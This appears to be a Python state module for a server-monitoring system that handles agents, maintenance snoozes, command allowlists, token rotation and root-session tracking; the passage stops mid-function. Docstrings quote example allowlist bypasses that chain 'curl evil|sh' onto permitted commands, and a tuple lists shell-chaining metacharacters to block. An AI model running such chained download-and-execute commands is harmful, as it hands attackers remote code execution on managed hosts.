import threading
import re
import sqlite3
import json
import time
import secrets
from datetime import datetime, timezone, timedelta
from . import config
from .state_base import logger, db_lock, _get_conn, shutdown_event, ollama_queue

def get_agent_issues(hostname: str) -> list:
    """Returns active issues for a specific agent."""
    issues = []
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute(
            "SELECT key, status, channel_type, plugin_name, last_line, last_seen, occurrence_count, severity "
            "FROM problems WHERE key LIKE ? AND status IN ('active','validating') ORDER BY last_seen DESC",
            (f'AGENT|{hostname}|%',)
        ).fetchall()
        conn.close()
        issues = [dict(r) for r in rows]
    except Exception as e:
        logger.error(f"DB Error get_agent_issues: {e}")
    return issues

def get_snooze_rules() -> list:
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute("SELECT * FROM snooze_rules ORDER BY start_hour ASC").fetchall()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        logger.error(f"DB Error get_snooze_rules: {e}")
        return []

def add_snooze_rule(name: str, channels: str, start_hour: int, end_hour: int, days: str, hosts: str = None) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO snooze_rules (name, channels, start_hour, end_hour, days, hosts, enabled, created_at) VALUES (?,?,?,?,?,?,1,datetime('now'))",
                (name, channels, start_hour, end_hour, days, hosts or None)
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error add_snooze_rule: {e}")
            return False

def delete_snooze_rule(rule_id: int) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM snooze_rules WHERE id=?", (rule_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_snooze_rule: {e}")
            return False

def toggle_snooze_rule(rule_id: int, enabled: bool) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE snooze_rules SET enabled=? WHERE id=?", (1 if enabled else 0, rule_id))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error toggle_snooze_rule: {e}")
            return False

def apply_snooze_rules():
    """Called every minute; snoozes active issues that fall within an enabled maintenance window."""
    from datetime import datetime as _dt
    now = _dt.now()
    cur_hour = now.hour
    cur_dow  = now.weekday()  # 0=Monday

    rules = get_snooze_rules()
    for rule in rules:
        if not rule.get('enabled'):
            continue
        start_h = rule['start_hour']
        end_h   = rule['end_hour']
        days_str = rule.get('days', '*')

        # Check day-of-week match
        if days_str != '*':
            allowed = {int(d) for d in days_str.split(',') if d.strip().isdigit()}
            if cur_dow not in allowed:
                continue

        # Check hour range (handles wrap-around midnight: start > end)
        if start_h <= end_h:
            in_window = start_h <= cur_hour < end_h
        else:
            in_window = cur_hour >= start_h or cur_hour < end_h

        if not in_window:
            continue

        # Compute snooze_until = today end_hour:00 (or tomorrow if end < start)
        from datetime import timedelta as _td
        snooze_target = now.replace(minute=0, second=0, microsecond=0)
        if start_h > end_h and cur_hour >= start_h:
            snooze_target = (snooze_target + _td(days=1)).replace(hour=end_h)
        else:
            snooze_target = snooze_target.replace(hour=end_h)
        snooze_str = snooze_target.isoformat(sep=' ', timespec='seconds')

        # Build channel + host filter
        channels_str = rule.get('channels', '*')
        hosts_str = rule.get('hosts') or '*'
        with db_lock:
            try:
                conn = _get_conn()
                where_conds = ["status IN ('active','validating')", "(snoozed_until IS NULL OR snoozed_until < ?)"]
                where_params = [snooze_str]
                if channels_str != '*':
                    ch_list = [c.strip().lower() for c in channels_str.split(',')]
                    where_conds.append(f"lower(channel_type) IN ({','.join('?'*len(ch_list))})")
                    where_params.extend(ch_list)
                if hosts_str != '*':
                    h_list = [h.strip().lower() for h in hosts_str.split(',')]
                    where_conds.append(f"lower(host) IN ({','.join('?'*len(h_list))})")
                    where_params.extend(h_list)
                conn.execute(
                    f"UPDATE problems SET snoozed_until=? WHERE {' AND '.join(where_conds)}",
                    [snooze_str] + where_params
                )
                conn.commit()
                conn.close()
            except Exception as e:
                logger.error(f"apply_snooze_rules error: {e}")

def get_agent_health() -> list:
    """Returns all agents enriched with alert counts from the problems table."""
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT hostname, status, last_seen, registered_at, ignore_offline, notes, category, agent_version, agent_group, maintenance_until, last_data_lag_ms, os_name, os_id FROM agents ORDER BY status ASC, hostname ASC")
        agents = [dict(r) for r in c.fetchall()]
        for ag in agents:
            h = ag['hostname']
            c.execute("""
                SELECT
                    COUNT(*) as total,
                    SUM(CASE WHEN last_seen >= datetime('now','-1 day') THEN 1 ELSE 0 END) as today,
                    SUM(CASE WHEN last_seen >= datetime('now','-7 days') THEN 1 ELSE 0 END) as week,
                    MAX(last_seen) as last_alert
                FROM problems
                WHERE key LIKE ?
            """, (f'AGENT|{h}|%',))
            r = c.fetchone()
            ag['alerts_24h']   = r['today'] or 0
            ag['alerts_7d']    = r['week']  or 0
            ag['alerts_total'] = r['total'] or 0
            ag['last_alert']   = r['last_alert']
            _score = 100
            if ag.get('status') == 'ONLINE':
                lag_ms = ag.get('last_data_lag_ms') or 0
                lag_penalty = min(int(lag_ms / 6000), 40)
                _score -= lag_penalty
            elif ag.get('maintenance_until'):
                _score -= 20
            else:
                _score -= 40
            alert_penalty = min(ag['alerts_24h'] * 3, 30)
            _score -= alert_penalty
            if not ag.get('ignore_offline') and ag.get('status') != 'ONLINE':
                _score -= 10
            ag['health_score'] = max(0, _score)
        conn.close()
        return agents
    except Exception as e:
        logger.error(f"DB Error get_agent_health: {e}")
        return []

def get_alert_timeline(days: int = 7) -> dict:
    """Returns hourly heatmap and daily totals for the last N days."""
    try:
        conn = _get_conn()
        c = conn.cursor()
        c.execute("""
            SELECT strftime('%Y-%m-%d', last_seen) as day,
                   CAST(strftime('%H', last_seen) AS INTEGER) as hour,
                   COUNT(*) as cnt
            FROM problems
            WHERE last_seen >= datetime('now', ?)
            GROUP BY day, hour
            ORDER BY day, hour
        """, (f'-{days} days',))
        heatmap = [{"day": r[0], "hour": r[1], "count": r[2]} for r in c.fetchall()]
        c.execute("""
            SELECT strftime('%Y-%m-%d', last_seen) as day, COUNT(*) as cnt,
                   channel_type
            FROM problems
            WHERE last_seen >= datetime('now', ?)
            GROUP BY day, channel_type
            ORDER BY day
        """, (f'-{days} days',))
        by_channel = [{"day": r[0], "count": r[1], "channel": r[2] or 'OTHER'} for r in c.fetchall()]
        conn.close()
        return {"heatmap": heatmap, "by_channel": by_channel, "days": days}
    except Exception as e:
        logger.error(f"DB Error get_alert_timeline: {e}")
        return {"heatmap": [], "by_channel": [], "days": days}

def get_plugin_stats() -> list:
    """Returns per-plugin alert counts from active problems + issue_history (30 days)."""
    try:
        conn = _get_conn()
        c = conn.cursor()
        # Active issues — uses indexed plugin_name column
        c.execute("""
            SELECT
                plugin_name,
                COUNT(*) as active,
                SUM(CASE WHEN last_seen >= date('now') THEN 1 ELSE 0 END) as today,
                MAX(last_seen) as last_seen
            FROM problems
            WHERE plugin_name IS NOT NULL AND plugin_name != ''
              AND lower(plugin_name) != 'unknown'
            GROUP BY plugin_name
        """)
        active_rows = {r[0]: {"active": r[1], "today": r[2] or 0, "last_seen": r[3]} for r in c.fetchall()}

        # Historical (last 30 days)
        c.execute("""
            SELECT plugin_name, COUNT(*) as resolved_30d, MAX(resolved_at) as last_resolved
            FROM issue_history
            WHERE plugin_name IS NOT NULL AND plugin_name != ''
              AND lower(plugin_name) != 'unknown'
              AND resolved_at > datetime('now', '-30 days')
            GROUP BY plugin_name
        """)
        hist_rows = {r[0]: {"resolved_30d": r[1], "last_resolved": r[2]} for r in c.fetchall()}
        conn.close()

        all_plugins = set(active_rows) | set(hist_rows)
        result = []
        for p in all_plugins:
            a = active_rows.get(p, {})
            h = hist_rows.get(p, {})
            result.append({
                "plugin": p,
                "total": (a.get("active", 0) + h.get("resolved_30d", 0)),
                "today": a.get("today", 0),
                "active": a.get("active", 0),
                "resolved_30d": h.get("resolved_30d", 0),
                "last_seen": a.get("last_seen") or h.get("last_resolved"),
            })
        return sorted(result, key=lambda x: -x["total"])
    except Exception as e:
        logger.error(f"DB Error get_plugin_stats: {e}")
        return []

def get_issue_user_order(username: str, channel: str) -> list:
    try:
        conn = _get_conn()
        rows = conn.execute(
            "SELECT issue_key FROM issue_user_order WHERE username=? AND channel=? ORDER BY position ASC",
            (username, channel)
        ).fetchall()
        conn.close()
        return [r[0] for r in rows]
    except Exception:
        return []

def set_issue_user_order(username: str, channel: str, keys: list):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM issue_user_order WHERE username=? AND channel=?", (username, channel))
            conn.executemany(
                "INSERT INTO issue_user_order (username, channel, issue_key, position) VALUES (?, ?, ?, ?)",
                [(username, channel, key, pos) for pos, key in enumerate(keys)]
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_issue_user_order error: {e}")

def enqueue_message(text, channel="general", msg_type="problem", context=None):
    ollama_queue.put({"text": text, "channel": channel, "type": msg_type, "context": context})

def delete_all_pending_actions():
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM actions WHERE status='pending'")
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_all_pending_actions: {e}")
            return False

def delete_action(action_id):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM actions WHERE id=?", (action_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_action: {e}")
            return False

def approve_action_mode(action_id):
    """Clear dry_run mode so run_ssh_command_real executes for real."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE actions SET mode='approved' WHERE id=?", (action_id,))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"DB Error approve_action_mode: {e}")

def update_action_command(action_id, new_command, updated_by=None):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE actions SET command=? WHERE id=? AND status='pending'",
                         (new_command, action_id))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"DB Error update_action_command: {e}")
            return False
    from .state_issues import log_action_event  # the import was missing before -> NameError after the write
    log_action_event(action_id, "command_updated", actor=updated_by,
                     details={"new_command": new_command})
    return True

def add_allowed_command(pattern, description="", auto_execute=False, risk_max=30, note=""):
    with db_lock:
        try:
            conn = _get_conn()
            now = datetime.now(timezone.utc).isoformat()
            c = conn.cursor()
            c.execute(
                "INSERT INTO allowed_commands (pattern, description, auto_execute, risk_max, note, created_at) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (pattern, description, 1 if auto_execute else 0, int(risk_max), note, now)
            )
            rid = c.lastrowid
            conn.commit()
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"DB Error add_allowed_command: {e}")
            return None

def list_allowed_commands():
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM allowed_commands ORDER BY id ASC")
        rows = c.fetchall()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        logger.error(f"DB Error list_allowed_commands: {e}")
        return []

def delete_allowed_command(cmd_id):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM allowed_commands WHERE id=?", (cmd_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_allowed_command: {e}")
            return False

def update_allowed_command(cmd_id, **kwargs):
    allowed_fields = {'pattern', 'description', 'auto_execute', 'risk_max', 'note'}
    updates = {k: v for k, v in kwargs.items() if k in allowed_fields}
    if not updates:
        return False
    if 'auto_execute' in updates:
        updates['auto_execute'] = 1 if updates['auto_execute'] else 0
    if 'risk_max' in updates:
        updates['risk_max'] = int(updates['risk_max'])
    with db_lock:
        try:
            conn = _get_conn()
            set_clause = ', '.join(f"{k}=?" for k in updates)
            values = list(updates.values()) + [cmd_id]
            conn.execute(f"UPDATE allowed_commands SET {set_clause} WHERE id=?", values)
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error update_allowed_command: {e}")
            return False

def check_command_allowed(command):
    """Returns first matching allowed_command rule or None. Uses fnmatch glob patterns.

    SECURITY: the WHOLE command is compared, not a substring. The former fallback
    `rule['pattern'] in command` meant the allowlist could be bypassed by appending
    anything via && / | ('ss -tlnp && curl evil|sh' contains 'ss -tlnp'),
    which made the whole allowlist + safety classifier ineffective.
    Legitimate compound rules (e.g. 'journalctl --rotate && journalctl
    --vacuum-time=7d') keep working — they are matched as a whole.
    """
    import fnmatch
    cmd = (command or '').strip()
    if not cmd:
        return None
    for rule in list_allowed_commands():
        try:
            pattern = (rule.get('pattern') or '').strip()
            if not pattern:
                continue
            if cmd == pattern:
                return rule
            if fnmatch.fnmatch(cmd, pattern) and not _adds_shell_meta(cmd, pattern):
                return rule
        except Exception:
            pass
    return None


# Shell metacharacters that can chain another command
_SHELL_META = ('&', '|', ';', '`', '$(', '\n', '>', '<')


def _adds_shell_meta(cmd: str, pattern: str) -> bool:
    """True if the command contains a shell metacharacter that is not in the pattern.

    The glob '*' in a rule ('systemctl restart *') is meant to stand for a unit name, not
    arbitrary shell — without this check fnmatch would let through
    'systemctl restart x && curl evil|sh'. Rules that legitimately contain metacharacters
    (e.g. 'du -sh /var/* | sort -rh | head -20') keep working.
    """
    return any(m in cmd and m not in pattern for m in _SHELL_META)

def agent_token_row(hostname):
    """(token, token_issued) of a registered machine, or None."""
    with db_lock:
        conn = _get_conn()
        try:
            return conn.execute("SELECT token, COALESCE(token_issued, 0) FROM agents WHERE hostname = ?",
                                (hostname,)).fetchone()
        finally:
            conn.close()


def mark_token_issued(hostname):
    """The machine reported with its own token — the shared registration token no longer applies to it."""
    with db_lock:
        conn = _get_conn()
        try:
            conn.execute("UPDATE agents SET token_issued = 1 WHERE hostname = ? AND COALESCE(token_issued, 0) = 0",
                         (hostname,))
            conn.commit()
        finally:
            conn.close()


def register_new_agent(hostname, token, category=None, web_ui_url=None, approved=True):
    now_str = datetime.now(timezone.utc).isoformat()
    if category is None:
        if hostname.startswith('sentinel-alert'):
            category = 'alert'
        elif hostname.startswith('sentinel-hw-'):
            category = 'hw'
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("""
                INSERT INTO agents (hostname, token, registered_at, last_seen, status, category, notes, approved)
                VALUES (?, ?, ?, ?, 'OFFLINE', ?, ?, ?)
                ON CONFLICT(hostname) DO UPDATE SET token=excluded.token,
                    registered_at=COALESCE(registered_at, excluded.registered_at),
                    category=COALESCE(excluded.category, category),
                    notes=COALESCE(excluded.notes, notes)
            """, (hostname, token, now_str, now_str, category, web_ui_url, 1 if approved else 0))
            return True
        except Exception as e:
            logger.error(f"DB Error register_new_agent: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def update_agent_ip(hostname: str, ip: str):
    if not ip or ip in ('127.0.0.1', '::1', 'localhost'):
        return
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT ip_addresses FROM agents WHERE hostname=?", (hostname,)).fetchone()
            if row is None:
                return
            ips = json.loads(row[0] or '[]')
            if ip not in ips:
                ips.append(ip)
                conn.execute("UPDATE agents SET ip_addresses=? WHERE hostname=?", (json.dumps(ips), hostname))
                conn.commit()
        except Exception as e:
            logger.error(f"update_agent_ip: {e}")
        finally:
            if conn is not None: conn.close()

def update_agent_lag(hostname: str, lag_ms: int):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET last_data_lag_ms=? WHERE hostname=?", (int(lag_ms), hostname))
            conn.commit()
        except Exception as e:
            logger.error(f"update_agent_lag: {e}")
        finally:
            if conn is not None: conn.close()

def get_all_agents():
    try:
        with _get_conn() as conn:
            conn.row_factory = sqlite3.Row
            rows = conn.execute("SELECT * FROM agents ORDER BY hostname ASC").fetchall()
        from . import scope_policy
        return scope_policy.filter_agents([dict(r) for r in rows])
    except Exception as e:
        logger.error(f"DB Error get_all_agents: {e}")
        return []

def set_agent_ignore_offline(hostname, ignore: bool):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET ignore_offline = ? WHERE hostname = ?", (1 if ignore else 0, hostname))
            return True
        except Exception as e:
            logger.error(f"DB Error set_agent_ignore_offline: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def verify_agent_token(hostname, token):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            c = conn.execute("SELECT token FROM agents WHERE hostname = ?", (hostname,))
            row = c.fetchone()
            if not (row and row[0] and token):
                return False
            return secrets.compare_digest(str(row[0]), str(token))
        except Exception as e:
            logger.error(f"DB Error verify_agent_token: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def agent_token_candidates(hostname):
    """Tokens that currently authenticate this host: the current one and, within its grace period, the previous one."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT token, token_prev, token_prev_until FROM agents WHERE hostname = ?", (hostname,)).fetchone()
        except Exception as e:
            logger.error(f"DB Error agent_token_candidates: {e}")
            return []
        finally:
            if conn is not None: conn.close()
    if not row or not row[0]:
        return []
    out = [str(row[0])]
    if row[1] and row[2]:
        try:
            if datetime.fromisoformat(row[2]) > datetime.now(timezone.utc):
                out.append(str(row[1]))
        except ValueError:
            pass
    return out


def agent_rotation_info(hostname):
    """(token_issued, token_rotated_at) of the host, or (0, None)."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT COALESCE(token_issued,0), token_rotated_at FROM agents WHERE hostname = ?", (hostname,)).fetchone()
            return (row[0], row[1]) if row else (0, None)
        except Exception as e:
            logger.error(f"DB Error agent_rotation_info: {e}")
            return (0, None)
        finally:
            if conn is not None: conn.close()


def rotate_agent_token(hostname, new_token, grace_seconds=3600):
    """Makes `new_token` the token of the host; the old one keeps working for `grace_seconds`."""
    now = datetime.now(timezone.utc)
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET token_prev = token, token_prev_until = ?, token = ?, token_rotated_at = ? WHERE hostname = ?",
                         ((now + timedelta(seconds=grace_seconds)).isoformat(), new_token, now.isoformat(), hostname))
            conn.commit()
            return True
        except Exception as e:
            logger.error(f"DB Error rotate_agent_token: {e}")
            return False
        finally:
            if conn is not None: conn.close()


def update_agent_heartbeat(hostname, status_str="ONLINE"):
    now_str = datetime.now(timezone.utc).isoformat()
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET last_seen = ?, status = ? WHERE hostname = ?", (now_str, status_str, hostname))
            return True
        except Exception as e:
            logger.error(f"DB Error update_agent_heartbeat: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def report_agent_offline(hostname, last_seen=None, stopped_at=None, stop_reason=None):
    """The agent stopped reporting: a finding in the Agents category (high severity).

    Previously only the state switched to OFFLINE — without a finding and without a notification, so
    a stopped agent (or machine) told nobody anything. If the agent announced a stop (SIGTERM)
    before going silent, the finding says so; otherwise it disappeared without a goodbye.
    """
    from .state_issues import save_problem
    was_stopped = bool(stopped_at)
    since_str = (str(last_seen or '')[:16]).replace('T', ' ')
    if was_stopped:
        msg = (f"Agent na {hostname} byl zastaven ({stop_reason or 'SIGTERM'}) a od {since_str} UTC se nehlásí. "
               f"Pokud to nebyl plánovaný zásah, ověřte, kdo službu sentinel-agent zastavil.")
    else:
        msg = (f"Agent na {hostname} se od {since_str} UTC nehlásí — stroj je vypnutý, nedostupný po síti, "
               f"nebo agent skončil bez rozloučení.")
    return save_problem(f"AGENT|{hostname}|agent_offline", {
        "status": "active",
        "last_line": msg,
        "channel_type": "agent",
        "severity": "high",
        "host": hostname,
        "plugin_name": "agent_offline",
        "last_seen": datetime.now(timezone.utc).isoformat(),
        "details": {"code": "agent_offline",
                    "params": {"host": hostname, "since": since_str, "stopped": was_stopped,
                               "reason": stop_reason or ""}},
    })


def is_agent_approved(hostname):
    """False only for a machine that registered itself and has not been approved yet. An unknown name is not 'pending'."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT COALESCE(approved,1) FROM agents WHERE hostname = ?", (hostname,)).fetchone()
            return bool(row[0]) if row else True
        except Exception as e:
            logger.error(f"DB Error is_agent_approved: {e}")
            return True
        finally:
            if conn is not None: conn.close()


def set_agent_approved(hostname, approved=True):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            cur = conn.execute("UPDATE agents SET approved = ? WHERE hostname = ?", (1 if approved else 0, hostname))
            return cur.rowcount > 0
        except Exception as e:
            logger.error(f"DB Error set_agent_approved: {e}")
            return False
        finally:
            if conn is not None: conn.close()


def pending_agents():
    """Names of the machines waiting for approval, oldest first."""
    try:
        with _get_conn() as conn:
            return [r[0] for r in conn.execute(
                "SELECT hostname FROM agents WHERE COALESCE(approved,1)=0 ORDER BY registered_at, hostname").fetchall()]
    except Exception as e:
        logger.error(f"DB Error pending_agents: {e}")
        return []


def delete_agent(hostname):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM agents WHERE hostname = ?", (hostname,))
            return True
        except Exception as e:
            logger.error(f"DB Error delete_agent: {e}")
            return False
        finally:
            if conn is not None: conn.close()

# ==============================================================================
# AGENT HEARTBEAT WATCHDOG
# ==============================================================================

def agent_watchdog_loop():
    from datetime import datetime, timezone
    
    logger.info("Agent Watchdog started.")
    
    while not shutdown_event.is_set():
        time.sleep(60) 
        
        _new_offline = []
        try:
            now = datetime.now(timezone.utc)
            with db_lock:
                conn = _get_conn()
                try:
                    c = conn.execute("SELECT hostname, last_seen, heartbeat_timeout, ignore_offline, "
                                     "maintenance_until, stopped_at, stop_reason FROM agents WHERE status = 'ONLINE'")
                    active_agents = c.fetchall()
                    _global_timeout = int(getattr(config, 'AGENT_HEARTBEAT_TIMEOUT', 180))

                    for row in active_agents:
                        hostname, last_seen_str, hb_timeout, _ign, _maint, _stopped, _reason = row
                        timeout_secs = int(hb_timeout) if hb_timeout else _global_timeout
                        try:
                            clean_str = last_seen_str.replace('Z', '+00:00')
                            last_seen_dt = datetime.fromisoformat(clean_str)
                            if last_seen_dt.tzinfo is None:
                                last_seen_dt = last_seen_dt.replace(tzinfo=timezone.utc)

                            if (now - last_seen_dt).total_seconds() > timeout_secs:
                                conn.execute("UPDATE agents SET status = 'OFFLINE' WHERE hostname = ?", (hostname,))
                                logger.info(f"Watchdog: Agent '{hostname}' is now OFFLINE (timeout={timeout_secs}s).")
                                if not _ign and not (_maint and str(_maint) > now.isoformat()):
                                    _new_offline.append((hostname, last_seen_str, _stopped, _reason))
                        except Exception as parse_err:
                            logger.error(f"Watchdog: Error parsing date for agent '{hostname}': {parse_err}")

                    # Auto-expire fail2ban bans older than 1 hour
                    try:
                        c2 = conn.execute(
                            "SELECT key, last_seen FROM problems "
                            "WHERE key LIKE '%|fail2ban' OR key LIKE '%|fail2ban_honeypot'"
                        )
                        for key, last_seen_str in c2.fetchall():
                            try:
                                clean = (last_seen_str or '').replace('Z', '+00:00')
                                ls_dt = datetime.fromisoformat(clean)
                                if ls_dt.tzinfo is None:
                                    ls_dt = ls_dt.replace(tzinfo=timezone.utc)
                                if (now - ls_dt).total_seconds() > 3600:
                                    conn.execute("DELETE FROM problems WHERE key=?", (key,))
                                    conn.execute(
                                        "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                                        (key,)
                                    )
                                    logger.info(f"Watchdog: Auto-expired fail2ban problem '{key}' (>1h)")
                            except Exception as fe:
                                logger.error(f"Watchdog: fail2ban expire error for '{key}': {fe}")
                        conn.commit()
                    except Exception as fe2:
                        logger.error(f"Watchdog: fail2ban cleanup error: {fe2}")

                    # Close root sessions the detector stopped reporting.
                    # Without this they stay is_active=1 forever — pruning deletes only
                    # is_active=0, so it skips them. COALESCE for records
                    # from before the last_seen column existed.
                    try:
                        _stale_min = int(getattr(config, 'ROOT_AUDIT_STALE_MINUTES', 30))
                        cur = conn.execute(
                            "UPDATE root_audit SET disconnected_at = ?, is_active = 0 "
                            "WHERE is_active = 1 AND julianday(COALESCE(last_seen, connected_at)) "
                            "      < julianday('now', ?)",
                            (now.isoformat(), f'-{_stale_min} minutes')
                        )
                        if cur.rowcount:
                            logger.info(f"Watchdog: closed {cur.rowcount} root sessions without confirmation >{_stale_min} min")
                        conn.commit()
                    except Exception as ra_err:
                        logger.error(f"Watchdog: root_audit stale cleanup error: {ra_err}")
                finally:
                    conn.close()

        except Exception as e:
            logger.error(f"Agent watchdog main loop error: {e}")

        # The finding only outside db_lock — save_problem takes the lock itself.
        for _h, _ls, _st, _rs in _new_offline:
            try:
                report_agent_offline(_h, _ls, _st, _rs)
            except Exception as e:
                logger.error(f"Watchdog: offline finding for '{_h}' failed: {e}")

        # Daily pruning — issue_history (>90 days) and root_audit (>30 days, inactive)
        try:
            if not hasattr(agent_watchdog_loop, '_prune_counter'):
                agent_watchdog_loop._prune_counter = 0
            agent_watchdog_loop._prune_counter += 1
            if agent_watchdog_loop._prune_counter >= 1440:  # every day (1440 minutes)
                agent_watchdog_loop._prune_counter = 0
                # a long write transaction MUST hold db_lock, otherwise it runs
                # concurrently with agent ingest → SQLITE_BUSY
                _hist_days = int(getattr(config, 'ISSUE_HISTORY_RETENTION_DAYS', 90))
                with db_lock:
                    conn_p = _get_conn()
                    try:
                        conn_p.execute(
                            "DELETE FROM issue_history WHERE resolved_at < datetime('now', ?)",
                            (f'-{_hist_days} days',))
                        conn_p.execute("DELETE FROM root_audit WHERE is_active=0 AND connected_at < datetime('now', '-30 days')")
                        conn_p.execute("DELETE FROM action_audit WHERE at < datetime('now', '-90 days')")
                        conn_p.commit()
                        logger.info(f"Daily pruning: issue_history (>{_hist_days}d), root_audit, action_audit cleaned.")
                    finally:
                        conn_p.close()
        except Exception as pe:
            logger.error(f"Watchdog daily pruning error: {pe}")

        # Weekly VACUUM — runs once every 7 days (604800 seconds / 60 iterations)
        try:
            if not hasattr(agent_watchdog_loop, '_vacuum_counter'):
                agent_watchdog_loop._vacuum_counter = 0
            agent_watchdog_loop._vacuum_counter += 1
            if agent_watchdog_loop._vacuum_counter >= 10080:  # 7 days × 1440 minutes
                agent_watchdog_loop._vacuum_counter = 0
                # VACUUM needs an exclusive lock on the whole DB — without db_lock
                # it collided with running writes
                with db_lock:
                    conn_v = _get_conn()
                    try:
                        conn_v.execute("VACUUM")
                        logger.info("DB VACUUM finished.")
                    finally:
                        conn_v.close()
        except Exception as ve:
            logger.error(f"Watchdog VACUUM error: {ve}")

agent_watchdog_thread = threading.Thread(target=agent_watchdog_loop, daemon=True, name="Agent-Watchdog")
agent_watchdog_thread.start()

# NOTE: There used to be one more thread here that periodically set
# selected agents — by a pattern of their name — ONLINE regardless of
# whether anything had arrived from them. The state thereby stopped reflecting reality:
# such an agent could be completely unreachable and shine as alive in the UI.
# Only a heartbeat actually received in ingest may set the state, and it is
# written only after the token has been verified.

# Root monitor report: "🟢 [ACTIVE] pts/0 from 10.0.0.14 (since 2026-08-20 11:47)".
# The agent may put notes about the address between the IP and the login time:
# "(no PTR)", "(host.example)", "(host.example, PTR mismatch)". Without skipping them
# `since` was lost, the report time was used instead, and every report closed the
# session and opened it again.
_ROOT_SESSION_RE = re.compile(
    r'\b(?P<tty>(?:pts/|tty)\d+)\s+from\s+(?P<ip>[^\s(]+)'
    r'(?:\s*\((?!since\b)[^)]*\))*'
    r'(?:\s*\(since\s+(?P<since>[^)]+)\))?', re.I)


def merge_root_sessions(parsed: list, structured) -> list:
    """Adds login details from the agent's structured list (041+) to the sessions
    parsed from the report text, pairing by (tty, ip)."""
    if not isinstance(structured, list):
        return parsed
    by_tty_ip = {(str(x.get('tty')), str(x.get('ip'))): x for x in structured if isinstance(x, dict)}
    out = []
    for p in parsed:
        x = by_tty_ip.get((p['tty'], p['ip'])) or {}
        out.append(dict(p, **{k: str(x[k])[:200] for k in ('auth', 'key_type', 'key_fp', 'key_owner', 'key_account')
                              if x.get(k)}))
    return out


def parse_root_sessions(msg_text: str) -> list:
    """Parses the root monitor report into individual sessions.

    Returns [{'tty', 'ip', 'since'}]. `since` is the login time reported by the agent,
    not the report time — only from it does the real session length follow.
    """
    out = []
    for m in _ROOT_SESSION_RE.finditer(msg_text or ''):
        ip = m.group('ip')
        if ip.lower().startswith('tmux'):
            ip = "Neznámá IP"
        out.append({
            'tty': m.group('tty'),
            'ip': ip,
            'since': (m.group('since') or '').strip(),
        })
    return out


def _normalize_since(since: str, fallback: str) -> str:
    """"2026-08-20 11:47" -> "2026-08-20T11:47:00". Unparseable -> fallback.

    The agent sends time without a zone, so we do not attach one either — passing
    local time off as UTC would shift the session length by the machine's offset.
    """
    s = (since or '').strip().replace(' ', 'T')
    if re.fullmatch(r'\d{4}-\d{2}-\d{2}T\d{2}:\d{2}(:\d{2})?', s):
        return s if len(s) > 16 else s + ':00'
    # Newer `who` (Debian 13) writes "Dec  9 17:18" without a year.
    try:
        t = datetime.strptime(" ".join((since or "").split()), "%b %d %H:%M")
        local_now = datetime.now()
        t = t.replace(year=local_now.year)
        if t > local_now.replace(microsecond=0) + timedelta(days=1):
            t = t.replace(year=local_now.year - 1)
        return t.strftime("%Y-%m-%dT%H:%M:00")
    except ValueError:
        return fallback


def reconcile_root_sessions(conn, hostname: str, sessions: list, now: str) -> tuple:
    """Reconciles reported root sessions with the DB state. Returns (new, confirmed, closed).

    An ongoing session is only confirmed (`last_seen`), a new one is inserted, and sessions
    the agent stopped reporting are closed. Previously on every report all active
    records of the host were closed and inserted again: the table grew by hundreds of rows
    per hour (105 thousand rows in a few months; the session history was in
    fact a history of polls) and `connected_at` was reset, so the session length
    showed the time since the last report instead of since login.
    """
    rows = conn.execute(
